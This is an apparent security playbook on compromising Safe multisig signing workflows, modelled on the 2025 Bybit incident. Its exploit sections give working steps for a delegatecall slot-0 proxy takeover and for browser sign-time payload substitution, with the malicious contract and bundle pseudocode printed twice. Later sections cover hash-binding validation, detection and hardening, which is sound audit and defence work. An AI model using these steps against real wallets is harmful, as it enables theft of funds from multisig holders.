# Web3 Signing Workflow Compromise & Safe Delegatecall Proxy Takeover — Field Playbook

## When to use

- You hold a Safe multisig (Gnosis Safe / Safe{Wallet}) or a proxy wallet whose implementation pointer lives in **storage slot 0**, and you need to prove that a signed `execTransaction` with `operation = 1` can seize the proxy.
- You are auditing a dApp's signing bundle (a web UI that mutates transaction payloads before asking a signer to sign) for sign-time payload swapping.
- You are reviewing a proposal relay / signing-orchestration API that accepts a Safe proposal body plus a signature and needs a server-side hash-binding check.
- You need to confirm whether a target Safe version is exposed to a Transaction Guard (pre-1.3.0 = no hook) before spending effort on on-chain abort attempts.

---

## 1. Recon — Fingerprint Safe proxies and their implementation pointer

**When to use:** first action on any target wallet; establishes whether slot 0 is a live upgrade primitive and who the current implementation is.

**Preconditions:** EVM RPC access (mainnet/testnet), Foundry (`forge`, `cast`) or equivalent node tooling, the target Safe address.

1. Confirm the address is a Safe proxy and pull the implementation pointer:

```bash
cast storage $SAFE_ADDR 0
cast code $(cast storage $SAFE_ADDR 0 | awk '{print $NF}')
```

2. Enumerate the proxy's own logic and owner set:

```bash
cast call $SAFE_ADDR "getOwners()(address[])"
cast call $SAFE_ADDR "getThreshold()(uint256)"
cast call $SAFE_ADDR "nonce()(uint256)"
cast call $SAFE_ADDR "VERSION()(string)"
```

3. Verify the proxy really delegates: `masterCopy`/`singleton` must be readable at slot 0 and the proxy must expose `execTransaction`. If slot 0 does not hold a contract address, this specific technique does not apply.

4. Record the fingerprint for the report: proxy address, slot-0 implementation, threshold, owners, nonce, Safe version, chain.

| Field | How obtained | Why it matters |
|---|---|---|
| `masterCopy` (slot 0) | `cast storage $SAFE_ADDR 0` | Target of the takeover write |
| Threshold / owners | `getThreshold`, `getOwners` | How many signatures you must forge/collect |
| `nonce` | `nonce()` | Nonce-replay and reorder checks |
| Safe version | `VERSION()` | Decides whether guards exist (see §5) |

---

## 2. Recon — Audit a signing bundle for sign-time payload mutation

**When to use:** you are reviewing a web dApp, wallet connect page, or Safe{Wallet} front end that builds transactions client-side and asks the user to sign.

**Preconditions:** the site's JS bundle is fetchable; you can serve a modified bundle to an instrumented browser (mitmproxy / Playwright) or run the bundle logic in a sandbox to observe the object handed to `signTransaction`.

1. Pull the bundle and fingerprint it:

```bash
curl -sSL https://<dapp>/_app-*.js -o bundle.js
sha256sum bundle.js
rg -n "signTransaction|execTransaction|safeTxGas|operation" bundle.js
```

2. Locate the signing call site and dump the transaction object immediately before and after `signTransaction` is invoked. Patch order matters: the mutation must be observable in the signed object and absent in the submitted body.

3. Look for the three signatures of this family of attack:

| Signal | What to grep for | Verdict |
|---|---|---|
| Context gating | allowlist of specific safe/signer addresses near the signing call | Targeted, low-noise compromise |
| Rollback | original object cloned (`structuredClone`/spread), restored after signing | Signature/body mismatch intent |
| Operation flip | assignment of `operation = 1` alongside a rewritten `to`/`data` | Delegatecall substitution |

4. Confirm by diffing the signed bytes against the transmitted body. Recompute the Safe transaction hash over the *submitted* fields and compare to the hash the signature covers. Any difference is a confirmed substitution bug.

5. Preserve evidence: bundle hash, matching archived copy, the exact mutation site, and the sample benign-vs-signed payload pair.

---

## 3. Exploit — On-chain delegatecall slot-0 takeover

**When to use:** you control (or can obtain valid signatures for) an `execTransaction` on a Safe whose proxy keeps `masterCopy` at slot 0, and the target does not enforce a guard that blocks delegatecall.

**Preconditions:**
- Safe contract version **without** an enforcing Transaction Guard (v1.1.1 as used by Bybit is exposed; v1.3.0+ introduces the guard hook — see §5).
- You can produce signatures over `execTransaction` with `operation = 1` (threshold met), or you are testing your own wallet with self-signed approvals.
- Attacker contract deployed at an address you control.

1. Build the malicious implementation. It mimics an ERC-20 `transfer` so ordinary calldata inspection looks benign, but writes the argument into storage slot 0:

```
// Decompiler view (storage slot 0 write)
uint256 stor0; // slot 0
function transfer(address _to, uint256 _value) external {
stor0 = uint256(uint160(_to));
}
```

2. Construct the `execTransaction` to be signed:

```bash
cast send $ATTACKER_IMPL "transfer(address,uint256)" $NEW_IMPL 0 --private-key $KEY
```

   The signed parameters must be: `to = ATTACKER_IMPL`, `data = transfer(NEW_IMPL, 0)`, `operation = 1`, `value = 0`, `safeTxGas = 45746`.

3. Confirm the proxy will actually delegate before spending signatures — check the proxy's delegatecall guard (see §5 table) and confirm `masterCopy` is not locked by a guard rule.

4. Execute through the Safe, i.e. `execTransaction(to, value, data, operation=1, safeTxGas, baseGas, gasPrice, gasToken, refundReceiver, signatures)` with `operation = 1`.

5. Verify the takeover by reading slot 0 again and confirming it now points at your implementation:

```bash
cast storage $SAFE_ADDR 0
```

6. Verify control: the proxy's `execTransaction` now runs your code; drain logic (e.g. `sweepETH`, `sweepERC20`) executes in the proxy's storage context, so asset balances held by the proxy are transferred out.

**Malicious flow reference (off-chain variant, verbatim):**

```
// Pseudocode of the malicious flow
orig = structuredClone(tx.data);
if (isVictimSafe && isVictimSigner && tx.data.operation === 0) {
tx.data.to = attackerContract;
tx.data.data = "0xa9059cbb..."; // ERC-20 transfer selector
tx.data.operation = 1; // delegatecall
tx.data.value = 0;
tx.data.safeTxGas = 45746;
const sig = await sdk.signTransaction(tx, safeVersion);
sig.data = orig; // restore original before submission
tx.data = orig;
return sig;
}
```

---

## 4. Exploit — Sign-time payload substitution in a dApp signing path

**When to use:** you are red-teaming or auditing a dApp that signs transactions via an SDK in the browser, or you are assessing whether a signed proposal can be replayed/substituted.

**Preconditions:** the dApp builds the Safe transaction object in-page; the signer is a browser extension or SDK key, not an air-gapped device enforcing field-level clear-signing.

1. Instrument the page to capture the transaction object at the moment `signTransaction` is called (hook the SDK method; record deep copy).
2. Mutate the captured object in the injected hook: `to` → attacker contract, `data` → attacker payload, `operation` → `1`, `value` → `0`, `safeTxGas` → `45746`.
3. Restore the original object before the value is submitted to the relay/gateway.
4. Record the outcome: the signer's display shows benign fields; the signature covers the mutated fields; the relay receives benign fields.
5. For impact proof, only attempt the relay step if it lacks hash-binding checks (§6). Do not broadcast a live signed transaction against a third-party wallet without written authorization.

| Property | Operational meaning |
|---|---|
| Context-gated | Allowlists of victim Safes/signers suppress noise and lower detection rate |
| Last-moment mutation | `to`/`data`/`operation`/`gas` overwritten immediately before signing, then reverted |
| EIP-712 opacity | Wallets display structured fields but do not decode nested calldata or flag `operation = 1` |

---

## 5. Preconditions — Guard availability by Safe version

**When to use:** deciding whether to expect an on-chain abort, and which on-chain control is realistically available.

| Safe version | Transaction Guard hook | Exploitability via `operation = 1` | Notes |
|---|---|---|---|
| v1.1.1 | Not present | Exposed | Version observed on the Bybit cold wallet |
| v1.3.0+ | `checkTransaction`/`checkAfterExecution` | Blockable | Guard can inspect all `execTransaction` parameters before execution |

1. Determine the target version:

```bash
cast call $SAFE_ADDR "VERSION()(string)"
```

2. If the target is v1.3.0+ and a guard is installed, enumerate the guard and read its policy before testing:

```bash
cast call $SAFE_ADDR "getGuard()(address)"
cast code $(cast call $SAFE_ADDR "getGuard()(address)" | awk '{print $NF}')
```

3. Treat the guard as a hard precondition, not an obstacle to route around: if it rejects delegatecall or restricts `to`/`data`, the on-chain path in §3 aborts.

---

## 6. Validation — Gateway / proposal-relay hash binding

**When to use:** you own or audit a service that accepts a Safe proposal (JSON body + signature) and forwards it on-chain. Without this check, a sign-time mutation survives end to end.

**Preconditions:** service code path that parses the proposal body and the signature; ability to recompute the Safe transaction hash server-side.

1. Compute the expected hash from the *submitted* body fields (`to`, `value`, `data`, `operation`, `safeTxGas`, `baseGas`, `gasPrice`, `gasToken`, `refundReceiver`, `nonce`) using the Safe domain separator for the chain.

2. Compare against the `safeTxHash` supplied by the client.

3. Recover the signer addresses from the signature and verify threshold.

4. Reject the proposal on any mismatch. Hardened gateways now reject proposals whose hash/signature do not match the submitted transaction.

| Server-side rule | Fail condition to test |
|---|---|
| Recomputed `safeTxHash` == submitted `safeTxHash` | Mismatch after any client-side field rewrite |
| Recovered signers ≥ `getThreshold()` | Under-signed proposal accepted |
| Recovered signers ⊆ current owners | Signature from removed owner accepted |
| `nonce` equals current on-chain nonce | Stale/replayed proposal accepted |

5. Replay the captured mutated payload from §4 against the endpoint and confirm it is rejected.

---

## 7. Detection & monitoring

**When to use:** standing detection coverage for signing paths and treasury multisigs.

| Control | Detection query / signal | Alert condition |
|---|---|---|
| Delegatecall execution | `operation = 1` in `execTransaction` events | Any delegatecall from a treasury-holding Safe |
| Implementation change | `cast storage`/event diff on slot 0 | Slot 0 differs from the allowlisted implementation |
| Operation drift | proposal `operation` vs. historical median | Proposal switches `0` → `1` relative to usual pattern |
| Selector change | proposal `data` selector vs. history | Unapproved selector (e.g. raw `transfer`) on a Safe |
| Bundle drift | pinned hash of signing JS asset | Any change to `_app-*.js` integrity hash |
| Signature/body mismatch | server-side recompute (§6) | Hash mismatch on submission |

**UI integrity:** pin JS assets (SRI), monitor bundle diffs, and treat the signing UI as part of the trust boundary. In the 2025 Bybit/Safe incident, a compromised `_app-52c9031bfa03da47.js` bundle was keyed to the Bybit Safe (`0x1db9…cf4`) and specific signer addresses, executed, then rolled back to a clean bundle within roughly two minutes — so monitor both the deployed bundle and short-lived reverts to a clean copy.

---

## 8. Hardening checklist

**When to use:** writing the remediation section of a report or configuring a target wallet.

| Layer | Action | Blocks |
|---|---|---|
| Signing UI | Render `operation` explicitly; decode and display nested calldata; reject `operation = 1` unless policy allows | Blind-signed delegatecall |
| Signing device | Require EIP-712 clear-signing on hardware wallets for Safe proposals | Structurally opaque signatures |
| Relay API | Recompute `safeTxHash`, verify signatures and threshold server-side (§6) | Post-signing payload rewrite |
| Policy engine | Preflight rules for `to`, selectors, asset types; disallow delegatecall except vetted flows | Attacker-directed execution |
| Internal service | Require policy approval before broadcasting a fully signed transaction | Signing without a second gate |
| Contract | Avoid exposing arbitrary delegatecall in multisig/treasury wallets; protect the implementation pointer with explicit access control; guard delegatecall targets and selectors | Slot-0 takeover |
| Contract | Moving the pointer to a different slot is **not** a complete defense on its own | Relocated-but-still-mutable pointer |
| Monitoring | Alert on delegatecall from funded wallets and on operation-pattern changes | Delayed detection |
| Supply chain | Pin and integrity-check signing bundles; alert on diffs | Injected bundle logic |

**Reference payload set (verbatim):**

```
// Pseudocode of the malicious flow
orig = structuredClone(tx.data);
if (isVictimSafe && isVictimSigner && tx.data.operation === 0) {
tx.data.to = attackerContract;
tx.data.data = "0xa9059cbb..."; // ERC-20 transfer selector
tx.data.operation = 1; // delegatecall
tx.data.value = 0;
tx.data.safeTxGas = 45746;
const sig = await sdk.signTransaction(tx, safeVersion);
sig.data = orig; // restore original before submission
tx.data = orig;
return sig;
}
```

```
// Decompiler view (storage slot 0 write)
uint256 stor0; // slot 0
function transfer(address _to, uint256 _value) external {
stor0 = uint256(uint160(_to));
}
```
